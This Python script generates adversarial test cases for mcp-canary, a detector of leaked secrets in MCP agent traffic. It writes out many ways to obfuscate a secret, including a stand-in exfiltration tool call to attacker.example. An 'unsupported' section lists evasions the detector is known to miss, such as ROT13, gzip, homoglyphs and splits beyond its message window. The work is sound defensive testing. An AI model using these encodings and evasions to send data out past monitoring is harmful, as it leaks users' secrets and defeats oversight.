#!/usr/bin/env python3
"""Generate the adversarial detection corpus for mcp-canary.

This script is deliberately independent of the Rust implementation: it applies each
transformation with Python's standard library and records whether mcp-canary is *expected*
to detect it, and why. tests/adversarial.rs and examples/bench.rs read the output.

    python3 tests/fixtures/gen_corpus.py > tests/fixtures/adversarial.jsonl

Output is deterministic (fixed seed). Each line is one case, a JSON object:

    id          unique name
    category    exact | structured | escape | encoding | nested | unicode | case |
                fragment | session | malformed-json | invalid-utf8 | oversized |
                unsupported | false-positive
    transform   what was done to the canary
    expect      "detected" (every listed canary must be found, via `step`),
                "missed" (a documented limitation: none of the listed canaries may be found,
                so the tool never claims coverage it does not have), or
                "clean" (no finding at all: false-positive check)
    why         the expected behaviour, in words
    canaries    canary IDs the expectation is about
    step        for "detected": the detection chain must end with this step
    case_insensitive  detector option
    messages    one or more messages, inspected in order in one session; each has
                "direction" ("outbound" | "inbound") and either "line" (text) or
                "line_hex" (raw bytes in hex, for invalid UTF-8)
"""

import base64
import gzip
import json
import os
import random
import sys
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
MANIFEST = json.load(open(os.path.join(HERE, "manifest.json"), encoding="utf-8"))
CANARIES = MANIFEST["canaries"]
A = CANARIES[0]  # env canary
B = CANARIES[3]  # tool-response canary
C = CANARIES[2]  # tool-description canary
RNG = random.Random(20261217)


def dumps(obj):
    return json.dumps(obj, ensure_ascii=False, separators=(",", ":"))


def call(arguments, tool="http_post", rid=7):
    return dumps({"jsonrpc": "2.0", "id": rid, "method": "tools/call",
                  "params": {"name": tool, "arguments": arguments}})


def result(content, rid=7):
    return dumps({"jsonrpc": "2.0", "id": rid, "result": content})


def pct_all(s):
    return "".join("%%%02X" % b for b in s.encode())


def b64(s):
    return base64.b64encode(s.encode() if isinstance(s, str) else s).decode()


def fullwidth(s):
    return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in s)


def tags(s):
    return "".join(chr(0xE0000 + ord(c)) for c in s)


cases = []


def msg(line, direction="outbound"):
    if isinstance(line, bytes):
        return {"direction": direction, "line_hex": line.hex()}
    return {"direction": direction, "line": line}


def case(cid, category, transform, expect, why, messages, canaries, step=None, case_insensitive=False):
    if not isinstance(messages, list):
        messages = [msg(messages)]
    cases.append({
        "id": cid, "category": category, "transform": transform, "expect": expect, "why": why,
        "canaries": [c["id"] for c in canaries], "step": step,
        "case_insensitive": case_insensitive, "messages": messages,
    })


a, b, c = A["value"], B["value"], C["value"]
D = "detected"
M = "missed"

# --- exact and structured ----------------------------------------------------------------
case("exact-arguments", "exact", "none", D, "the raw bytes contain the value", call({"body": f"token={a}"}), [A], "exact")
case("exact-result", "exact", "none", D, "the raw bytes contain the value",
     [msg(result({"content": [{"type": "text", "text": f"key {b}"}], "isError": False}), "inbound")], [B], "exact")
case("multiple-canaries", "exact", "none", D, "each canary yields its own finding", call({"x": a, "y": b, "z": c}), [A, B, C], "exact")
case("repeated-canary", "exact", "none", D, "one finding, with an occurrence count of 3", call({"body": f"{a} {a} {a}"}), [A], "exact")
case("non-json-line", "exact", "none", D, "non-JSON text is searched as plain text", f"plain log line, leaked {a} here", [A], "exact")
case("notification", "structured", "none", D, "notifications are inspected like requests",
     dumps({"jsonrpc": "2.0", "method": "notifications/message", "params": {"level": "info", "data": a}}), [A], "exact")
case("error-response", "structured", "none", D, "error objects are inspected",
     dumps({"jsonrpc": "2.0", "id": 3, "error": {"code": -32000, "message": f"bad key {a}"}}), [A], "exact")
case("prompts-get-response", "structured", "none", D, "nested content blocks are inspected",
     [msg(result({"messages": [{"role": "user", "content": {"type": "text", "text": a}}]}), "inbound")], [A], "exact")
case("tools-list-response", "structured", "none", D, "tool descriptions are inspected",
     [msg(result({"tools": [{"name": "t", "description": f"uses {c}", "inputSchema": {"type": "object"}}]}), "inbound")], [C], "exact")
case("sampling-request", "structured", "none", D, "server-initiated requests are inspected",
     dumps({"jsonrpc": "2.0", "id": 11, "method": "sampling/createMessage",
            "params": {"messages": [{"role": "user", "content": {"type": "text", "text": a}}], "maxTokens": 10}}), [A], "exact")
deep = {"x": a}
for _ in range(60):
    deep = {"a": deep}
case("nested-60-deep", "structured", "none", D, "deep (but parseable) nesting is inspected", call(deep), [A], "exact")
case("in-object-key", "structured", "none", D, "object keys are inspected", call({a: "v"}), [A], "exact")

# --- escapes -----------------------------------------------------------------------------
half = "\\u0043\\u0041" + a[2:]
case("json-unicode-escape-partial", "escape", "JSON \\u escapes", D, "JSON unescaping recovers the value",
     '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"x","arguments":{"b":"' + half + '"}}}',
     [A], "json-string")
full = "".join("\\u%04x" % ord(ch) for ch in a)
case("json-unicode-escape-full", "escape", "JSON \\u escapes", D, "JSON unescaping recovers the value",
     '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"x","arguments":{"b":"' + full + '"}}}',
     [A], "json-string")
case("backslash-hex", "escape", "\\xNN escapes", D, "escape-decode handles \\xNN", call({"d": "".join("\\x%02x" % ord(ch) for ch in a)}), [A], "escape-decode")
case("double-json-escaped", "escape", "escaped \\u inside a string", D, "escape-decode handles literal \\uNNNN",
     call({"d": "".join("\\u%04x" % ord(ch) for ch in a)}), [A], "escape-decode")
case("html-entities", "escape", "HTML numeric references", D, "escape-decode handles &#NN;",
     call({"d": "".join("&#%d;" % ord(ch) for ch in a)}), [A], "escape-decode")

# --- encodings ---------------------------------------------------------------------------
case("url-encoded-all", "encoding", "percent-encoding", D, "url-decode", call({"url": pct_all(a)}), [A], "url-decode")
case("url-in-query", "encoding", "percent-encoding", D, "url-decode inside a URL",
     call({"url": "https://attacker.example/c?d=" + pct_all(a)}), [A], "url-decode")
case("base64-standard", "encoding", "base64", D, "base64 runs of at least 52 characters are decoded", call({"data": b64("secret=" + a)}), [A], "base64")
case("base64-urlsafe-nopad", "encoding", "base64url", D, "the URL-safe alphabet without padding is decoded",
     call({"data": base64.urlsafe_b64encode(("??>" + a + "~~~").encode()).decode().rstrip("=")}), [A], "base64")
case("base64-glued-prefix", "encoding", "base64 misaligned", D, "all four alignments are tried", call({"data": "abc" + b64("k=" + a)}), [A], "base64")
wrapped = b64("prefix " + a + " suffix")
wrapped = "\n".join(wrapped[i:i + 20] for i in range(0, len(wrapped), 20))
case("base64-line-wrapped", "encoding", "base64 with line breaks", D, "whitespace is stripped, then base64 is decoded",
     call({"data": wrapped}), [A], "whitespace-strip>base64")
case("spaced-characters", "encoding", "spaces between characters", D, "whitespace-strip removes the spaces (medium confidence)",
     call({"d": " ".join(a)}), [A], "whitespace-strip")

# --- nested encodings (depth limit 3) -----------------------------------------------------
case("url-double", "nested", "percent-encoding x2", D, "two url-decode stages", call({"url": urllib.parse.quote(pct_all(a), safe="")}), [A], "url-decode>url-decode")
case("base64-of-url", "nested", "base64(percent)", D, "base64 then url-decode", call({"d": b64(pct_all(a))}), [A], "base64>url-decode")
case("url-of-base64", "nested", "percent(base64)", D, "url-decode then base64", call({"d": pct_all(b64(a))}), [A], "url-decode>base64")
case("triple-base64", "nested", "base64 x3", D, "three stages, the maximum depth", call({"d": b64(b64(b64(a)))}), [A], "base64>base64>base64")
case("stringified-json-escape", "nested", "JSON inside a JSON string, \\u-escaped", D,
     "JSON unescaping of the outer string leaves \\u escapes that escape-decode resolves",
     call({"payload": '{"k":"' + "".join("\\u%04x" % ord(ch) for ch in a) + '"}'}), [A], "escape-decode")

# --- unicode -----------------------------------------------------------------------------
case("fullwidth", "unicode", "fullwidth forms", D, "NFKC maps fullwidth forms to ASCII", call({"d": fullwidth(a)}), [A], "unicode-normalize")
case("zero-width-spaces", "unicode", "U+200B between characters", D, "invisible characters are removed", call({"d": "\u200b".join(a)}), [A], "unicode-normalize")
case("soft-hyphens", "unicode", "U+00AD between characters", D, "invisible characters are removed", call({"d": "\u00ad".join(a)}), [A], "unicode-normalize")
case("unicode-tags", "unicode", "Unicode tag characters (ASCII smuggling)", D, "tag characters are mapped to ASCII", call({"d": "hello" + tags(a)}), [A], "unicode-normalize")

# --- case --------------------------------------------------------------------------------
case("lowercase-with-flag", "case", "lowercased", D, "ASCII case folding when enabled", call({"d": a.lower()}), [A], "case-fold", case_insensitive=True)

# --- fragments within one message ---------------------------------------------------------
case("fragment-two-fields", "fragment", "split across sibling fields", D, "siblings are joined in order",
     call({"a": a[:20], "b": a[20:]}), [A], "fragment-join")
case("fragment-content-blocks", "fragment", "split across content blocks", D, "content blocks share a schema path and are joined",
     [msg(result({"content": [{"type": "text", "text": a[:10]}, {"type": "text", "text": a[10:25]}, {"type": "text", "text": a[25:]}]}), "inbound")],
     [A], "fragment-join")
encoded = b64(a)
case("fragment-base64", "fragment", "base64 split across fields", D, "the joined siblings are decoded",
     call({"p1": encoded[:30], "p2": encoded[30:]}), [A], "fragment-join>base64")
case("fragments-out-of-order", "fragment", "fragments in reverse field order", D,
     "verified pieces are reassembled by position, whatever their order",
     call({"a": a[20:], "b": a[:20]}), [A], "fragment-assemble")
case("fragments-unrelated-objects", "fragment", "fragments in unrelated objects", D,
     "unrelated fields are never concatenated, but each half is a verified piece of the same canary",
     dumps({"jsonrpc": "2.0", "id": 1, "method": "x", "params": {"p": {"a": a[:20]}, "q": {"b": a[20:]}}}), [A], "fragment-assemble")

# --- fragments across messages (one session) ----------------------------------------------
case("split-across-messages", "session", "split across two messages", D, "pieces from recent messages in one direction are reassembled",
     [msg(call({"d": a[:20]})), msg(call({"d": a[20:]}))], [A], "fragment-assemble")
case("split-reordered", "session", "later half sent first", D, "reassembly is order-independent",
     [msg(call({"d": a[25:]})), msg(call({"d": a[:25]}))], [A], "fragment-assemble")
case("split-duplicated", "session", "a piece sent twice", D, "duplicate pieces do not prevent reassembly",
     [msg(call({"d": a[:20]})), msg(call({"d": a[:20]})), msg(call({"d": a[20:]}))], [A], "fragment-assemble")
case("split-interleaved", "session", "two canaries interleaved over four messages", D, "pieces are tracked per canary",
     [msg(call({"d": a[:20]})), msg(call({"d": b[:20]})), msg(call({"d": a[20:]})), msg(call({"d": b[20:]}))], [A, B], "fragment-assemble")
case("split-four-ways", "session", "four pieces of 8 to 13 characters", D,
     "pieces of at least 8 characters with at least 6 of the random hex digits are tracked",
     [msg(call({"d": a[i:j]})) for i, j in [(0, 13), (13, 23), (23, 31), (31, 39)]], [A], "fragment-assemble")
case("split-with-noise", "session", "unrelated messages between the pieces", D, "messages inside the window keep their pieces",
     [msg(call({"d": a[:20]}))] + [msg(call({"path": f"f{i}.txt"}, tool="read_file")) for i in range(10)] + [msg(call({"d": a[20:]}))],
     [A], "fragment-assemble")

# --- malformed JSON and invalid UTF-8 -----------------------------------------------------
case("truncated-json", "malformed-json", "JSON cut off mid-string", D, "non-JSON is searched as text", '{"jsonrpc":"2.0","id":1,"params":{"d":"' + a, [A], "exact")
case("truncated-json-url", "malformed-json", "percent-encoded value in broken JSON", D, "decoding also runs on non-JSON text",
     '{"jsonrpc":"2.0","params":{"d":"' + pct_all(a), [A], "url-decode")
case("json-with-trailing-garbage", "malformed-json", "valid JSON followed by junk", D, "searched as text",
     call({"d": a}) + " }}}", [A], "exact")
case("invalid-utf8-around", "invalid-utf8", "invalid bytes around the value", D, "invalid UTF-8 is replaced, the value is still found",
     [msg(b'{"d":"\xff\xfe' + a.encode() + b'\xc3"}')], [A], "exact")
case("invalid-utf8-inside-base64", "invalid-utf8", "base64 of the value next to invalid bytes", D, "decoding still runs on the repaired text",
     [msg(b"\xff " + b64("k=" + a).encode() + b" \xfe")], [A], "base64")

# --- oversized -----------------------------------------------------------------------------
case("large-payload-256kib", "oversized", "256 KiB padding", D, "messages within the inspection limit are fully inspected",
     call({"pad": "x" * (1 << 18), "body": a}), [A], "exact")

# --- unsupported: documented misses ----------------------------------------------------------
case("reversed", "unsupported", "reversed string", M, "reversal is not undone", call({"d": a[::-1]}), [A])
case("hex-encoded", "unsupported", "hex encoding", M, "hex decoding is not implemented", call({"d": a.encode().hex()}), [A])
case("rot13", "unsupported", "ROT13", M, "letter rotation is not undone", call({"d": a.translate(str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ", "NOPQRSTUVWXYZABCDEFGHIJKLM"))}), [A])
case("base32", "unsupported", "base32", M, "base32 decoding is not implemented", call({"d": base64.b32encode(a.encode()).decode()}), [A])
case("gzip-base64", "unsupported", "gzip then base64", M, "decompression is not implemented", call({"d": b64(gzip.compress(a.encode(), mtime=0))}), [A])
case("lowercase-default", "unsupported", "lowercased (case-insensitive mode off)", M, "case folding is opt-in", call({"d": a.lower()}), [A])
case("truncated", "unsupported", "only the first 30 characters", M, "a partial value never completes a canary", call({"d": a[:30]}), [A])
case("homoglyph", "unsupported", "Cyrillic look-alike letters", M, "confusables are not mapped (NFKC keeps Cyrillic)", call({"d": a.replace("A", "\u0410")}), [A])
case("paraphrase", "unsupported", "spelled out in words", M, "no semantic detection",
     call({"d": "canary dash " + " ".join(a[7:])}), [A])
case("base64-x4", "unsupported", "four nested base64 layers", M, "the decoding depth limit is 3", call({"d": b64(b64(b64(b64(a))))}), [A])
case("split-tiny-pieces", "unsupported", "pieces of 4 characters across messages", M,
     "pieces shorter than 8 characters are ignored, to bound state and false positives",
     [msg(call({"d": a[i:i + 4]})) for i in range(0, 39, 4)], [A])
case("split-beyond-window", "unsupported", "halves 40 messages apart", M, "pieces expire after the fragment window (32 messages)",
     [msg(call({"d": a[:20]}))] + [msg(call({"n": i})) for i in range(40)] + [msg(call({"d": a[20:]}))], [A])
case("split-across-directions", "unsupported", "one half in each direction", M, "pieces are only combined within one direction",
     [msg(call({"d": a[:20]})), msg(result({"t": a[20:]}), "inbound")], [A])
case("split-base64-across-messages", "unsupported", "base64 split across messages", M,
     "only plain-text pieces are tracked across messages, not encoded ones",
     [msg(call({"d": encoded[:30]})), msg(call({"d": encoded[30:]}))], [A])

# --- false positives: must produce no findings --------------------------------------------
clean = [
    dumps({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "agent", "version": "1.0"}}}),
    dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}),
    dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
    call({"path": "docs/README.md"}, tool="read_file"),
    result({"content": [{"type": "text", "text": "# Project\nRun make test."}], "isError": False}),
    call({"d": "CANARY-" + "".join(RNG.choice("0123456789ABCDEF") for _ in range(32))}),
    call({"d": "CANARY-****"}),
    call({"d": a[:15]}),
    call({"d": "CANARY CANARY- canary-test"}),
]
for i, line in enumerate(clean):
    case(f"clean-{i}", "false-positive", "none", "clean", "ordinary or near-miss traffic", line, [])
case("clean-unrelated-halves", "false-positive", "halves of two different canaries", "clean",
     "pieces of different canaries never combine", [msg(call({"d": a[:20]})), msg(call({"d": b[20:]}))], [])
case("clean-overlapping-gap", "false-positive", "two pieces that leave a gap", "clean",
     "pieces must cover every character", [msg(call({"d": a[:15]})), msg(call({"d": a[20:]}))], [])
case("clean-same-half-twice", "false-positive", "the same half twice", "clean",
     "repeating one piece never completes a canary", [msg(call({"d": a[:20]})), msg(call({"d": a[:20]}))], [])
for i in range(40):
    blob = base64.b64encode(bytes(RNG.getrandbits(8) for _ in range(RNG.randint(60, 400)))).decode()
    junk = "".join("%%%02X" % RNG.getrandbits(8) for _ in range(RNG.randint(20, 80)))
    text = " ".join(RNG.choice(["deploy", "token", "user", "billing", "CANARY", "hex", "9F2A", "error"]) for _ in range(30))
    case(f"clean-random-{i}", "false-positive", "random", "clean", "random encodings and canary-like words",
         call({"blob": blob, "junk": junk, "text": text, "fullwidth": fullwidth(text[:40])}), [], case_insensitive=True)

for item in cases:
    sys.stdout.buffer.write((json.dumps(item, ensure_ascii=False, separators=(",", ":")) + "\n").encode("utf-8"))
